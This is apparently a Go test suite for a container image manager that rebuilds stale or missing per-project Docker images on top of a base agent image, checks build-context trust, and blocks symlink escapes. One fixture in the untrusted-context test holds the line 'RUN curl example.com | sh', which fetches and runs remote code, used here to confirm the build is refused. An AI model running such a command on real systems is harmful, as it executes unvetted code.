package container

import (
	"context"
	"errors"
	"fmt"
	"io/fs"
	"log/slog"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/mock"
	"github.com/stretchr/testify/require"
	"github.com/stretchr/testify/suite"

	"github.com/radutopala/loop/internal/buildctx"
	"github.com/radutopala/loop/internal/osutil"
)

type ChildImagesSuite struct {
	suite.Suite
	client *MockDockerClient
	files  map[string][]byte
	// events records build marks, handoffs and file writes, in order;
	// eventsMu guards it, as the cascade's builds run concurrently.
	eventsMu sync.Mutex
	events   []string
	// writeErr fails the manager's file writes.
	writeErr error
	// distrust makes the owner trust no build context, distrustDir none of
	// that project's; trustErr and keepErr fail TrustedBuild and KeepBuild.
	distrust          bool
	distrustDir       string
	trustErr, keepErr error
}

func TestChildImagesSuite(t *testing.T) {
	suite.Run(t, new(ChildImagesSuite))
}

func (s *ChildImagesSuite) SetupTest() {
	s.client = new(MockDockerClient)
	s.client.On("ImageEnv", mock.Anything, mock.Anything).Maybe().Return(nil, nil)
	s.files = map[string][]byte{}
	s.events = nil
	s.writeErr = nil
	s.distrust, s.distrustDir = false, ""
	s.trustErr, s.keepErr = nil, nil
}

// contextFiles fingerprints the in-memory build context in contextDir.
func (s *ChildImagesSuite) contextFiles(contextDir string) buildctx.Files {
	return buildctx.Files{"Dockerfile": buildctx.FileDigest(s.files[contextDir+"/Dockerfile"], defaultDockerfileMode)}
}

// TrustedBuild trusts each project's current build context, unless
// distrusted.
func (s *ChildImagesSuite) TrustedBuild(dir string) (buildctx.Files, error) {
	if s.trustErr != nil || s.distrust || dir == s.distrustDir {
		return nil, s.trustErr
	}
	return s.contextFiles(dir + "/.loop/container"), nil
}

// KeepBuild records the keep in events.
func (s *ChildImagesSuite) KeepBuild(dir, rel string, _ []byte, mode fs.FileMode) error {
	s.record("keep " + dir + " " + rel + " " + mode.String())
	return s.keepErr
}

// record appends e to events.
func (s *ChildImagesSuite) record(e string) {
	s.eventsMu.Lock()
	defer s.eventsMu.Unlock()
	s.events = append(s.events, e)
}

// handoff is the RebuildStale handoff, recorded in events.
func (s *ChildImagesSuite) handoff() { s.record("handoff") }

// beginBuild is the manager's build marker, recorded in events.
func (s *ChildImagesSuite) beginBuild(images ...string) func() {
	s.record("begin " + strings.Join(images, ","))
	return func() { s.record("end " + strings.Join(images, ",")) }
}

// newMgr builds a manager over the mock client with an in-memory filesystem
// and a static project list.
func (s *ChildImagesSuite) newMgr(projects []ChildProject, listErr error) *ChildImageManager {
	m := NewChildImageManager(s.client, "loop-agent:latest", func(context.Context) ([]ChildProject, error) {
		return projects, listErr
	}, s.beginBuild, slog.Default())
	m.readFile = func(path string) ([]byte, error) {
		if b, ok := s.files[path]; ok {
			return b, nil
		}
		return nil, fs.ErrNotExist
	}
	m.writeFile = func(_, path string, data []byte) error {
		if s.writeErr != nil {
			return s.writeErr
		}
		s.files[path] = data
		s.record("write " + path)
		return nil
	}
	// Builds from the context itself, which then needs no cleanup.
	m.snapshot = func(_, contextDir string) (string, buildctx.Files, func(), error) {
		return contextDir, s.contextFiles(contextDir), func() {}, nil
	}
	m.SetBuildTrust(s)
	return m
}

func dfPath(dir string) string { return dir + "/.loop/container/Dockerfile" }

func (s *ChildImagesSuite) TestRebuildsStaleChild() {
	s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\nRUN true\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:parent1"}, nil)
	// child labeled with an OLD parent id → stale → rebuild with new label
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").
		Return(map[string]string{ParentIDLabel: "sha256:old"}, nil)
	s.client.On("ImageBuildFileLabels", mock.Anything, "/proj/.loop/container", "Dockerfile", "proj-agent:latest",
		map[string]string{ParentIDLabel: "sha256:parent1"}).Return(nil)

	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "proj-agent:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertExpectations(s.T())
}

func (s *ChildImagesSuite) TestSkipsFreshChild() {
	s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:parent1"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").
		Return(map[string]string{ParentIDLabel: "sha256:parent1"}, nil)

	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "proj-agent:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertNotCalled(s.T(), "ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, mock.Anything, mock.Anything)
}

func (s *ChildImagesSuite) TestSkipsChildBuiltMeanwhile() {
	s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:parent1"}, nil)
	// Stale when the cascade looks, built on the new base (by a run's
	// BuildMissing) by the time its turn comes.
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").
		Return(map[string]string{ParentIDLabel: "sha256:old"}, nil).Once()
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").
		Return(map[string]string{ParentIDLabel: "sha256:parent1"}, nil).Once()

	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "proj-agent:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertNotCalled(s.T(), "ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, mock.Anything, mock.Anything)
	require.Equal(s.T(), []string{"begin proj-agent:latest", "handoff", "end proj-agent:latest"}, s.events)
}

func (s *ChildImagesSuite) TestCascadeHoldsOnlyTheImageItBuilds() {
	s.files[dfPath("/slow")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:parent1"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, "slow-agent:latest").Return(nil, errors.New("no such image"))
	building := make(chan struct{})
	release := make(chan struct{})
	s.client.On("ImageBuildFileLabels", mock.Anything, "/slow/.loop/container", "Dockerfile", "slow-agent:latest",
		map[string]string{ParentIDLabel: "sha256:parent1"}).
		Run(func(mock.Arguments) {
			close(building)
			<-release
		}).Return(nil)
	s.client.On("ImageList", mock.Anything, "proj-agent:latest").Return([]string{"sha256:c"}, nil)

	m := s.newMgr([]ChildProject{{DirPath: "/slow", Image: "slow-agent:latest", Autobuild: true}}, nil)
	done := make(chan struct{})
	go func() {
		m.RebuildStale(context.Background(), func() {})
		close(done)
	}()
	<-building

	// A run on another project's image goes on while the cascade builds.
	require.NoError(s.T(), m.BuildMissing(context.Background(), "proj-agent:latest", true, []string{"/proj"}, func() {
		s.Fail("proj-agent:latest exists; nothing to build")
	}))
	close(release)
	<-done
	s.client.AssertExpectations(s.T())
}

func (s *ChildImagesSuite) TestRebuildsUnlabeledChild() {
	// Pre-feature child images have no parent label → treated as stale once.
	s.files[dfPath("/proj")] = []byte("FROM loop-agent\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").
		Return(map[string]string{}, nil)
	s.client.On("ImageBuildFileLabels", mock.Anything, "/proj/.loop/container", "Dockerfile", "proj-agent:latest",
		map[string]string{ParentIDLabel: "sha256:p"}).Return(nil)

	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "proj-agent:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertExpectations(s.T())
}

func (s *ChildImagesSuite) TestInspectErrorTreatedAsStale() {
	// A child image that doesn't exist yet inspects with an error → build it.
	s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").
		Return(map[string]string(nil), errors.New("no such image"))
	s.client.On("ImageBuildFileLabels", mock.Anything, "/proj/.loop/container", "Dockerfile", "proj-agent:latest",
		map[string]string{ParentIDLabel: "sha256:p"}).Return(nil)

	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "proj-agent:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertExpectations(s.T())
}

func (s *ChildImagesSuite) TestBuildErrorContinuesToNextChild() {
	s.files[dfPath("/a")] = []byte("FROM loop-agent:latest\n")
	s.files[dfPath("/b")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, mock.Anything).Return(map[string]string{}, nil)
	s.client.On("ImageBuildFileLabels", mock.Anything, "/a/.loop/container", "Dockerfile", "a-agent:latest", mock.Anything).
		Return(errors.New("build boom"))
	s.client.On("ImageBuildFileLabels", mock.Anything, "/b/.loop/container", "Dockerfile", "b-agent:latest", mock.Anything).
		Return(nil)

	m := s.newMgr([]ChildProject{
		{DirPath: "/a", Image: "a-agent:latest", Autobuild: true},
		{DirPath: "/b", Image: "b-agent:latest", Autobuild: true},
	}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertExpectations(s.T())
	// Every stale child is marked before the base build hands over, and each
	// is released as soon as its own build is done, failed or not; the
	// builds run concurrently, so they end in either order.
	require.Equal(s.T(), []string{"begin a-agent:latest", "begin b-agent:latest", "handoff"}, s.events[:3])
	require.ElementsMatch(s.T(), []string{"end a-agent:latest", "end b-agent:latest"}, s.events[3:])
}

// Stale children build concurrently, at most parallel at once.
func (s *ChildImagesSuite) TestBuildsChildrenInParallel() {
	images := []string{"a", "b", "c"}
	var projects []ChildProject
	for _, n := range images {
		s.files[dfPath("/"+n)] = []byte("FROM loop-agent:latest\n")
		projects = append(projects, ChildProject{DirPath: "/" + n, Image: n + "-agent:latest", Autobuild: true})
	}
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, mock.Anything).Return(map[string]string{}, nil)

	// Each build waits until two builds run at once, so a cascade that
	// builds one at a time would never get past the first.
	var running, peak atomic.Int32
	both := make(chan struct{})
	var once sync.Once
	s.client.On("ImageBuildFileLabels", mock.Anything, mock.Anything, "Dockerfile", mock.Anything, mock.Anything).
		Run(func(mock.Arguments) {
			n := running.Add(1)
			defer running.Add(-1)
			for {
				p := peak.Load()
				if n <= p || peak.CompareAndSwap(p, n) {
					break
				}
			}
			if n == 2 {
				once.Do(func() { close(both) })
			}
			select {
			case <-both:
			case <-time.After(5 * time.Second):
			}
		}).Return(nil)

	m := s.newMgr(projects, nil)
	m.parallel = 2
	done := make(chan struct{})
	go func() {
		m.RebuildStale(context.Background(), s.handoff)
		close(done)
	}()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		s.FailNow("the cascade didn't finish")
	}
	s.client.AssertNumberOfCalls(s.T(), "ImageBuildFileLabels", 3)
	require.Equal(s.T(), int32(2), peak.Load())
	select {
	case <-both:
	default:
		s.Fail("no two builds ran at once")
	}
}

// The base build must not hand over before the child is marked, or a run
// could start on the old project image in between; the mark lasts until the
// child's build is done.
func (s *ChildImagesSuite) TestMarksChildBeforeHandoffUntilBuilt() {
	s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, "proj-agent:latest").Return(map[string]string{}, nil)
	s.client.On("ImageBuildFileLabels", mock.Anything, "/proj/.loop/container", "Dockerfile", "proj-agent:latest", mock.Anything).
		Run(func(mock.Arguments) { s.record("build proj-agent:latest") }).
		Return(nil)

	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "proj-agent:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	require.Equal(s.T(), []string{
		"begin proj-agent:latest", "handoff", "build proj-agent:latest", "end proj-agent:latest",
	}, s.events)
}

// However the cascade ends early, the base build is handed over exactly once.
func (s *ChildImagesSuite) TestHandoffWhenNothingToRebuild() {
	tests := []struct {
		name  string
		setup func(m *ChildImageManager)
	}{
		{name: "no base image name", setup: func(m *ChildImageManager) { m.baseImage = "" }},
		{name: "base image missing", setup: func(*ChildImageManager) {
			s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{}, nil)
		}},
		{name: "listing projects fails", setup: func(m *ChildImageManager) {
			s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
			m.listProjects = func(context.Context) ([]ChildProject, error) { return nil, errors.New("db down") }
		}},
		{name: "no stale child", setup: func(*ChildImageManager) {
			s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
		}},
	}
	for _, tc := range tests {
		s.Run(tc.name, func() {
			s.SetupTest()
			m := s.newMgr(nil, nil)
			tc.setup(m)
			m.RebuildStale(context.Background(), s.handoff)
			require.Equal(s.T(), []string{"handoff"}, s.events)
		})
	}
}

func (s *ChildImagesSuite) TestSkipsIneligibleProjects() {
	// no override / same-as-base / autobuild off / duplicate image / no
	// Dockerfile / Dockerfile from another base — none may trigger a build.
	s.files[dfPath("/foreign")] = []byte("FROM ubuntu:24.04\n")
	s.files[dfPath("/dup")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageInspectLabels", mock.Anything, "dup-agent:latest").
		Return(map[string]string{ParentIDLabel: "sha256:p"}, nil)

	m := s.newMgr([]ChildProject{
		{DirPath: "/none", Image: "", Autobuild: true},
		{DirPath: "/base", Image: "loop-agent:latest", Autobuild: true},
		{DirPath: "/optout", Image: "opt-agent:latest", Autobuild: false},
		{DirPath: "/dup", Image: "dup-agent:latest", Autobuild: true},
		{DirPath: "/dup2", Image: "dup-agent:latest", Autobuild: true},
		{DirPath: "/nodf", Image: "nodf-agent:latest", Autobuild: true},
		{DirPath: "/foreign", Image: "foreign-agent:latest", Autobuild: true},
	}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertNotCalled(s.T(), "ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, mock.Anything, mock.Anything)
}

func (s *ChildImagesSuite) TestNoBaseImageSkipsCascade() {
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{}, nil)
	m := s.newMgr([]ChildProject{{DirPath: "/proj", Image: "x:latest", Autobuild: true}}, nil)
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertNotCalled(s.T(), "ImageInspectLabels", mock.Anything, mock.Anything)
}

func (s *ChildImagesSuite) TestBaseImageListErrorSkipsCascade() {
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string(nil), errors.New("docker down"))
	m := s.newMgr(nil, nil)
	m.RebuildStale(context.Background(), s.handoff)
}

func (s *ChildImagesSuite) TestListProjectsErrorSkipsCascade() {
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	m := s.newMgr(nil, errors.New("db down"))
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertNotCalled(s.T(), "ImageInspectLabels", mock.Anything, mock.Anything)
}

func (s *ChildImagesSuite) TestNewManagerDefaultsReadFile() {
	m := NewChildImageManager(s.client, "loop-agent:latest", nil, nil, slog.Default())
	require.NotNil(s.T(), m.readFile)
	_, err := m.readFile("/definitely/not/a/file")
	require.Error(s.T(), err)
}

func TestDockerfileFromBase(t *testing.T) {
	cases := []struct {
		name    string
		content string
		want    bool
	}{
		{"plain match", "FROM loop-agent:latest\n", true},
		{"untagged match", "FROM loop-agent\n", true},
		{"alias stage", "FROM loop-agent:latest AS base\nFROM scratch\n", true},
		{"platform flag", "FROM --platform=linux/amd64 loop-agent:latest\n", true},
		{"case insensitive", "from loop-agent:latest\n", true},
		{"later stage", "FROM golang:1.26 AS build\nFROM loop-agent:latest\n", true},
		{"other base", "FROM ubuntu:24.04\n", false},
		{"other tag", "FROM loop-agent:v1\n", false},
		{"comment only", "# FROM loop-agent:latest is not an instruction? it is a comment line\n", false},
		{"empty", "", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			require.Equal(t, tc.want, dockerfileFromBase(tc.content, "loop-agent:latest"))
		})
	}
}

func (s *ChildImagesSuite) TestEmptyBaseImageNoop() {
	m := s.newMgr(nil, nil)
	m.baseImage = ""
	m.RebuildStale(context.Background(), s.handoff)
	s.client.AssertNotCalled(s.T(), "ImageList", mock.Anything, mock.Anything)
}

func (s *ChildImagesSuite) TestBuildMissing() {
	const image = "proj-agent:latest"
	labels := map[string]string{ParentIDLabel: "sha256:p"}
	missing := func(c *MockDockerClient) {
		c.On("ImageList", mock.Anything, image).Return([]string{}, nil)
		c.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	}
	builds := func(contextDir string, err error) func(c *MockDockerClient) {
		return func(c *MockDockerClient) {
			missing(c)
			c.On("ImageBuildFileLabels", mock.Anything, contextDir, "Dockerfile", image, labels).Return(err)
		}
	}
	tests := []struct {
		name        string
		image       string
		autobuild   bool
		dirs        []string
		files       map[string]string
		readErr     error
		writeErr    error
		keepErr     error
		distrust    bool
		distrustDir string
		setup       func(c *MockDockerClient)
		wantErr     string
		wantEvents  []string
		wantFiles   map[string]string
	}{
		{name: "no image override", image: "", autobuild: true},
		{name: "the base image itself", image: "loop-agent", autobuild: true},
		{name: "autobuild off", image: image},
		{
			name: "image exists", image: image, autobuild: true,
			setup: func(c *MockDockerClient) {
				c.On("ImageList", mock.Anything, image).Return([]string{"sha256:c"}, nil)
			},
		},
		{
			name: "image list fails", image: image, autobuild: true,
			setup: func(c *MockDockerClient) {
				c.On("ImageList", mock.Anything, image).Return([]string(nil), errors.New("daemon down"))
			},
		},
		{
			name: "base image missing", image: image, autobuild: true, dirs: []string{"/proj"},
			setup: func(c *MockDockerClient) {
				c.On("ImageList", mock.Anything, image).Return([]string{}, nil)
				c.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{}, nil)
			},
		},
		{name: "no dirs", image: image, autobuild: true, dirs: []string{""}, setup: missing},
		{
			name: "Dockerfile not FROM the base", image: image, autobuild: true, dirs: []string{"/proj"},
			files: map[string]string{"/proj": "FROM alpine\n"},
			setup: missing,
		},
		{
			name: "worktree Dockerfile not FROM the base, none in the project", image: image, autobuild: true,
			dirs:  []string{"/proj/wt", "/proj"},
			files: map[string]string{"/proj/wt": "FROM alpine\n"},
			setup: missing,
		},
		{
			name: "Dockerfile unreadable", image: image, autobuild: true, dirs: []string{"/proj"},
			readErr: fs.ErrPermission, setup: missing,
		},
		{
			name: "builds from the worktree's parent", image: image, autobuild: true, dirs: []string{"/proj/wt", "/proj"},
			files:      map[string]string{"/proj": "FROM loop-agent:latest\n"},
			setup:      builds("/proj/.loop/container", nil),
			wantEvents: []string{"build", "begin " + image, "end " + image},
		},
		{
			name: "writes a Dockerfile into the project", image: image, autobuild: true, dirs: []string{"/proj/wt", "/proj"},
			setup:      builds("/proj/.loop/container", nil),
			wantEvents: []string{"write " + dfPath("/proj"), "keep /proj Dockerfile -rw-r--r--", "build", "begin " + image, "end " + image},
			wantFiles:  map[string]string{dfPath("/proj"): defaultDockerfile("loop-agent:latest")},
		},
		{
			name: "keeping the project trusted fails", image: image, autobuild: true, dirs: []string{"/proj"},
			keepErr:    errors.New("trust store locked"),
			setup:      builds("/proj/.loop/container", nil),
			wantEvents: []string{"write " + dfPath("/proj"), "keep /proj Dockerfile -rw-r--r--", "build", "begin " + image, "end " + image},
		},
		{
			name: "builds from the worktree when it has the Dockerfile", image: image, autobuild: true, dirs: []string{"/proj/wt", "/proj"},
			files:      map[string]string{"/proj/wt": "FROM loop-agent:latest\nRUN true\n"},
			setup:      builds("/proj/wt/.loop/container", nil),
			wantEvents: []string{"build", "begin " + image, "end " + image},
		},
		{
			name: "builds the project's trusted context checked out in a worktree", image: image, autobuild: true, dirs: []string{"/proj/wt", "/proj"},
			files:       map[string]string{"/proj/wt": "FROM loop-agent:latest\nRUN true\n", "/proj": "FROM loop-agent:latest\nRUN true\n"},
			distrustDir: "/proj/wt",
			setup:       builds("/proj/wt/.loop/container", nil),
			wantEvents:  []string{"build", "begin " + image, "end " + image},
		},
		{
			name: "untrusted build context", image: image, autobuild: true, dirs: []string{"/proj"},
			files:    map[string]string{"/proj": "FROM loop-agent:latest\nRUN curl example.com | sh\n"},
			distrust: true, setup: missing,
			wantErr:    "image proj-agent:latest failed to build: " + errUntrustedBuild.Error(),
			wantEvents: []string{"build", "begin " + image, "end " + image},
		},
		{
			name: "writing the Dockerfile fails", image: image, autobuild: true, dirs: []string{"/proj", ""},
			writeErr: fs.ErrPermission, setup: missing,
			wantErr: "writing /proj/.loop/container/Dockerfile: permission denied",
		},
		{
			name: "build fails", image: image, autobuild: true, dirs: []string{"/proj"},
			files:      map[string]string{"/proj": "FROM loop-agent:latest\n"},
			setup:      builds("/proj/.loop/container", errors.New("RUN failed")),
			wantErr:    "image proj-agent:latest failed to build: RUN failed",
			wantEvents: []string{"build", "begin " + image, "end " + image},
		},
	}
	for _, tc := range tests {
		s.Run(tc.name, func() {
			s.SetupTest()
			for dir, content := range tc.files {
				s.files[dfPath(dir)] = []byte(content)
			}
			s.writeErr = tc.writeErr
			s.keepErr = tc.keepErr
			s.distrust, s.distrustDir = tc.distrust, tc.distrustDir
			if tc.setup != nil {
				tc.setup(s.client)
			}

			m := s.newMgr(nil, nil)
			if tc.readErr != nil {
				m.readFile = func(string) ([]byte, error) { return nil, tc.readErr }
			}
			err := m.BuildMissing(context.Background(), tc.image, tc.autobuild, tc.dirs, func() {
				s.record("build")
			})
			if tc.wantErr != "" {
				require.EqualError(s.T(), err, tc.wantErr)
			} else {
				require.NoError(s.T(), err)
			}
			require.Equal(s.T(), tc.wantEvents, s.events)
			for path, content := range tc.wantFiles {
				require.Equal(s.T(), content, string(s.files[path]))
			}
			if tc.wantEvents == nil || tc.distrust {
				s.client.AssertNotCalled(s.T(), "ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, mock.Anything, mock.Anything)
			}
			s.client.AssertExpectations(s.T())
		})
	}
}

// buildRecorder is a BuildRecorder that keeps its calls.
type buildRecorder struct {
	mu    sync.Mutex
	calls []string
}

func (r *buildRecorder) RecordBuild(image, dir string, err error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.calls = append(r.calls, fmt.Sprintf("%s %s: %v", image, dir, err))
}

func (r *buildRecorder) ForgetFailures() {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.calls = append(r.calls, "forget")
}

func (s *ChildImagesSuite) TestRecordsBuilds() {
	const image = "proj-agent:latest"
	project := []ChildProject{{DirPath: "/proj", Image: image, Autobuild: true}}
	stale := func(ctx context.Context, m *ChildImageManager) { m.RebuildStale(ctx, func() {}) }
	missing := func(dirs ...string) func(context.Context, *ChildImageManager) {
		return func(ctx context.Context, m *ChildImageManager) {
			_ = m.BuildMissing(ctx, image, true, dirs, func() {})
		}
	}
	tests := []struct {
		name     string
		run      func(context.Context, *ChildImageManager)
		stopped  bool
		buildErr error
		want     []string
	}{
		{name: "a stale image", run: stale, want: []string{"forget", image + " /proj: <nil>"}},
		{name: "a stale image that fails", run: stale, buildErr: errors.New("RUN failed"), want: []string{"forget", image + " /proj: RUN failed"}},
		{name: "a stale image cut short", run: stale, stopped: true, buildErr: context.Canceled, want: []string{"forget"}},
		{name: "a missing image", run: missing("/proj"), want: []string{image + " /proj: <nil>"}},
		{name: "a missing image that fails in a worktree", run: missing("/proj/wt", "/proj"), buildErr: errors.New("RUN failed"), want: []string{image + " /proj: RUN failed"}},
		{name: "a missing image cut short", run: missing("/proj"), stopped: true, buildErr: context.Canceled},
	}
	for _, tc := range tests {
		s.Run(tc.name, func() {
			s.SetupTest()
			s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\n")
			s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
			s.client.On("ImageList", mock.Anything, image).Return([]string{}, nil).Maybe()
			s.client.On("ImageInspectLabels", mock.Anything, image).Return(map[string]string(nil), errors.New("no such image")).Maybe()
			s.client.On("ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, image, mock.Anything).Return(tc.buildErr)
			ctx, cancel := context.WithCancel(context.Background())
			defer cancel()
			if tc.stopped {
				cancel()
			}
			rec := &buildRecorder{}
			m := s.newMgr(project, nil)
			m.SetBuildRecorder(rec)
			tc.run(ctx, m)
			require.Equal(s.T(), tc.want, rec.calls)
		})
	}
}

func (s *ChildImagesSuite) TestBuildMissingCutShort() {
	s.files[dfPath("/proj")] = []byte("FROM loop-agent:latest\n")
	s.client.On("ImageList", mock.Anything, "proj-agent:latest").Return([]string{}, nil)
	s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return([]string{"sha256:p"}, nil)
	s.client.On("ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, mock.Anything, mock.Anything).Return(context.Canceled)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	err := s.newMgr(nil, nil).BuildMissing(ctx, "proj-agent:latest", true, []string{"/proj"}, func() {})
	require.ErrorIs(s.T(), err, context.Canceled)
	require.EqualError(s.T(), err, "building image proj-agent:latest: context canceled")
}

func (s *ChildImagesSuite) TestRebuild() {
	const image = "proj-agent:latest"
	projects := []ChildProject{
		{DirPath: "/none"},
		{DirPath: "/other", Image: "other:latest"},
		{DirPath: "/nofile", Image: image},
		{DirPath: "/proj", Image: image}, // autobuild off
	}
	base := func(ids []string, err error) func() {
		return func() { s.client.On("ImageList", mock.Anything, "loop-agent:latest").Return(ids, err) }
	}
	builds := func(err error) func() {
		return func() {
			base([]string{"sha256:p"}, nil)()
			s.client.On("ImageBuildFileLabels", mock.Anything, "/proj/.loop/container", "Dockerfile", image,
				map[string]string{ParentIDLabel: "sha256:p"}).Return(err)
		}
	}
	tests := []struct {
		name       string
		image      string
		dockerfile string
		listErr    error
		setup      func()
		wantErr    string
		want       []string
	}{
		{name: "builds", image: "proj-agent", dockerfile: "FROM loop-agent:latest\n", setup: builds(nil), want: []string{image + " /proj: <nil>"}},
		{name: "build fails", image: image, dockerfile: "FROM loop-agent:latest\n", setup: builds(errors.New("RUN failed")), want: []string{image + " /proj: RUN failed"}},
		{name: "listing projects fails", image: image, listErr: errors.New("db locked"), wantErr: "listing projects: db locked"},
		{name: "no project uses it", image: "gone:latest", wantErr: ErrNoProjectImage.Error()},
		{name: "not FROM the base", image: image, dockerfile: "FROM alpine\n", wantErr: ErrNoProjectImage.Error()},
		{name: "base lookup fails", image: image, dockerfile: "FROM loop-agent:latest\n", setup: base(nil, errors.New("daemon down")), wantErr: "finding the base image loop-agent:latest: daemon down"},
		{name: "no base", image: image, dockerfile: "FROM loop-agent:latest\n", setup: base(nil, nil), wantErr: "the base image loop-agent:latest doesn't exist; rebuild it first"},
	}
	for _, tc := range tests {
		s.Run(tc.name, func() {
			s.SetupTest()
			if tc.dockerfile != "" {
				s.files[dfPath("/proj")] = []byte(tc.dockerfile)
			}
			if tc.setup != nil {
				tc.setup()
			}
			rec := &buildRecorder{}
			m := s.newMgr(projects, tc.listErr)
			m.SetBuildRecorder(rec)
			ended := make(chan struct{})
			m.beginBuild = func(images ...string) func() {
				s.record("begin " + strings.Join(images, ","))
				return func() { close(ended) }
			}

			// The request that asked for the build is over before it is.
			ctx, cancel := context.WithCancel(context.Background())
			err := m.Rebuild(ctx, tc.image)
			cancel()
			if tc.wantErr != "" {
				require.EqualError(s.T(), err, tc.wantErr)
				require.Empty(s.T(), s.events)
				return
			}
			require.NoError(s.T(), err)
			<-ended
			require.Equal(s.T(), []string{"begin " + image}, s.events)
			require.Equal(s.T(), tc.want, rec.calls)
			s.client.AssertExpectations(s.T())
		})
	}
}

func (s *ChildImagesSuite) TestDefaultDockerfileIsFromBase() {
	require.True(s.T(), dockerfileFromBase(defaultDockerfile("loop-agent:latest"), "loop-agent:latest"))
}

func TestWriteFileMkdir(t *testing.T) {
	root := t.TempDir()
	path := filepath.Join(root, ".loop", "container", "Dockerfile")
	require.NoError(t, writeFileMkdir(root, path, []byte("FROM loop-agent:latest\n")))
	got, err := os.ReadFile(path)
	require.NoError(t, err)
	require.Equal(t, "FROM loop-agent:latest\n", string(got))

	// The dir can't be created under a file.
	require.Error(t, writeFileMkdir(root, filepath.Join(path, "Dockerfile"), nil))

	// A Dockerfile that's a dangling symlink out of root isn't written
	// through, and neither is a container dir that leads out.
	host := t.TempDir()
	for _, link := range []struct{ at, to string }{
		{filepath.Join(root, "a", ".loop", "container", "Dockerfile"), filepath.Join(host, "Dockerfile")},
		{filepath.Join(root, "b", ".loop", "container"), host},
	} {
		require.NoError(t, os.MkdirAll(filepath.Dir(link.at), 0o755))
		require.NoError(t, os.Symlink(link.to, link.at))
	}
	for _, project := range []string{"a", "b"} {
		dir := filepath.Join(root, project)
		require.True(t, osutil.IsEscape(writeFileMkdir(dir, filepath.Join(dir, childDockerfileRelPath), nil)))
	}
	require.NoFileExists(t, filepath.Join(host, "Dockerfile"))
}

func (s *ChildImagesSuite) TestBuildMissingNoBase() {
	m := s.newMgr(nil, nil)
	m.baseImage = ""
	require.NoError(s.T(), m.BuildMissing(context.Background(), "proj-agent:latest", true, []string{"/proj"}, func() {}))
	s.client.AssertNotCalled(s.T(), "ImageList", mock.Anything, mock.Anything)
}

func (s *ChildImagesSuite) TestBuild() {
